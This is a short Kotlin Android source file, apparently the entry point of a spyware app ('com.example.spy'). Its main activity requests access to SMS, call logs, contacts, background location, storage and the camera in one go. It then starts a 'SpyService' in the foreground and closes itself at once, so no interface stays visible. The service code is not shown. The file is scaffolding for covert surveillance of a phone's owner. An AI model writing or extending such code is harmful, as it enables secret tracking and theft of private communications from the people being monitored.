package com.example.spy

import android.Manifest
import android.content.Intent
import android.os.Bundle
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {
    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        val perms = arrayOf(
            Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_CONTACTS,
            Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_BACKGROUND_LOCATION,
            Manifest.permission.READ_EXTERNAL_STORAGE, Manifest.permission.CAMERA,
            Manifest.permission.POST_NOTIFICATIONS
        )
        requestPermissions(perms, 1)
        startForegroundService(Intent(this, SpyService::class.java))
        finish()
    }
}
